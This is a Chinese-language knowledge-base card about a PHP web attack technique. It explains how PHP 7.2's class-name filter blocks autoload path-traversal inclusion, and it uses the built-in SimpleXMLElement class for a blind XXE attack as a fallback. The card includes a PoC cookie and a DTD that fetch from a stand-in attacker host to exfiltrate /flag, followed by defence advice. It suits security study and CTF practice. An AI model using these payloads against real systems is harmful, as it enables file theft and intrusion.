---
id: web-php-file-inclusion-php72-autoload-classname-filter-builtin-simplexml-xxe
title: PHP 7.2+ __autoload 前类名 strspn 过滤：带 / 的穿越类名不再触发 autoload，改用内置类 SimpleXMLElement 做 blind XXE
type: scenario
domain: web
path: web/php/file-inclusion
technique: php72-autoload-classname-filter-builtin-class-xxe-fallback
tags:
- php
- autoload
- lfi
- xxe
- builtin-class
- simplexml
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1381
  verified_at: '2026-12-18T21:59:57+08:00'
  notes: 已对照原文核对：PHP 7.2 类名字符集 strspn 过滤源码（0123456789_ a-z A-Z \200-\377 \\）、class_exists+__autoload include 基础链、SimpleXMLElement cookie 形态 theme=SimpleXMLElement-http://.../blind.xml-2-true、GET theme/string/default/keyword 入口与原文一致；卡片未含比赛名/题目名/来源 URL。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-php72-autoload-classname-filter-builtin-simplexml-xxe/
draft: false
kb_aliases:
- PHP 7.2 __autoload 过滤
- class_exists 类名 过滤 字符
- __autoload 路径穿越失效
- PHP 7.2 内置类 SimpleXMLElement XXE
---

## 一句话结论

PHP 7.2 起把类名交给 `__autoload` 前会用 `strspn` 校验字符集（仅 `0-9 a-z A-Z _`、`0x80-0xFF` 与 `\`）：`class_exists('../../etc/passwd')` 这类带 `/`、`.` 的类名直接返回 NULL，不再进 `__autoload($cls){ include $cls; }` 的路径穿越 LFI；退路是选**内置类**（字母类名合法）——用 `SimpleXMLElement` 构造参数（`dataIsURL=true`）做 blind XXE 读文件/外带。

## 原理

- PHP 7.2 源码在调 autoload 前校验类名（注释：`Verify class name before passing it to __autoload()`）：
```c
if (!key && strspn(ZSTR_VAL(name), "0123456789_abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ\200...\377\\") != ZSTR_LEN(name)) {
    zend_string_release(lc_name);
    return NULL;   /* 非法类名不触发 __autoload */
}
```
  允许集里没有 `/`、`.`、`:`，所以 `../` 之类的类名在 7.2+ 不再触发 autoload（原文在 7.2.13 实测不可读 /flag）。
- `class_exists('SimpleXMLElement')` 对内置类返回 true，不需要 autoload → 后续 `new $_($args...)` 可实例化内置类并控制构造参数：
  `if ($_=@$_GET['theme']) { ... new $_($string, $default, $keyword, @$_GET['store']); }`
  或 cookie 分支 `$args = explode('-', $_COOKIE['theme']); new $args[0]($args[1], $args[2], $args[3], '');`
- `SimpleXMLElement::__construct($data, $options=2, $dataIsURL=true)`：data 当 URL 加载，`options=2`（LIBXML_NOENT）解析外部实体 → 指向攻击者 XML/DTD → blind XXE 读 /flag 外带。
- cookie 形态（原文）：`theme=SimpleXMLElement-http://attacker/blind.xml-2-true`。

## 触发条件

- PHP ≥ 7.2（类名过滤生效）；存在 `class_exists($x)` 后 `new $x(...)` 或 cookie/参数驱动 `new $args[0](...)`。
- 构造参数可控，且未禁用 SimpleXMLElement（disable_classes）。
- 可出网访问攻击者 XML/DTD 服务器；libxml 允许外部实体。

## 利用步骤

1. `phpinfo()` 确认 PHP 7.2.13；本地验证 `class_exists('../..')` 不触发 autoload（路径穿越类名失效）。
2. `var_dump(get_declared_classes())` 列出内置类，挑 SimpleXMLElement。
3. 触发：`Cookie: theme=SimpleXMLElement-http://attacker/blind.xml-2-true`（cookie 按 `-` explode 成 4 个构造参数）。
4. attacker 上放 blind.xml + 外带 DTD（参数实体 + `php://filter` 读 /flag），从访问日志取内容。
5. 另一入口：GET `theme=SimpleXMLElement&string=http://attacker/blind.xml&default=2&keyword=true`。

## PoC

```http
GET / HTTP/1.1
Host: target
Cookie: theme=SimpleXMLElement-http://attacker/blind.xml-2-true
```

blind.xml（OOB XXE，读 /flag 外带）：
```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY % int SYSTEM "http://attacker/send.xml"> %int; %all; %send;]>
```

## 变体与关联

- 基础（旧版 PHP 直接穿越 include）：[[web-php-file-inclusion-autoload-classname-traversal-include]]；该卡所述 "class_exists 不做类名合法性校验" 仅适用于 PHP < 7.2。
- 内置类实例化 LIST：[[web-php-rce-class-exists-new-classname-builtin-instantiation]]（GlobIterator/SimpleXMLElement 等）。
- SimpleXMLElement dataIsURL blind XXE 细节：[[web-php-native-class-simplexml-xxe-datalisurl]]。
- 7.2+ 允许的高字节 0x80-0xFF 与 `\` 说明 payload 只能靠「合法类名」——包括内置类与命名空间名。

## 检测与防御

- 升级 PHP 8（`__autoload` 移除、外部实体默认关闭）。
- 不要把用户输入当类名；必须动态实例化时用白名单。
- 关 `allow_url_fopen`/libxml 外部实体（`libxml_disable_entity_loader`、LIBXML_NONET）。
